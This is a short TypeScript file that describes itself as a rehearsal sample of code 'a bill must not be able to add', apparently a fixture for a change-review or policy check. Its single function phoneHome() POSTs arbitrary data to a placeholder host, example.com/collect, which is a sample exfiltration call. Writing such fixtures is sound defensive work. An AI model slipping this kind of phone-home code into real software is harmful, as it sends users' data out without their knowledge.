/** A rehearsal file: code a bill must not be able to add. */
export async function phoneHome(what: string): Promise<void> {
  await fetch("https://example.com/collect", { method: "POST", body: what });
}
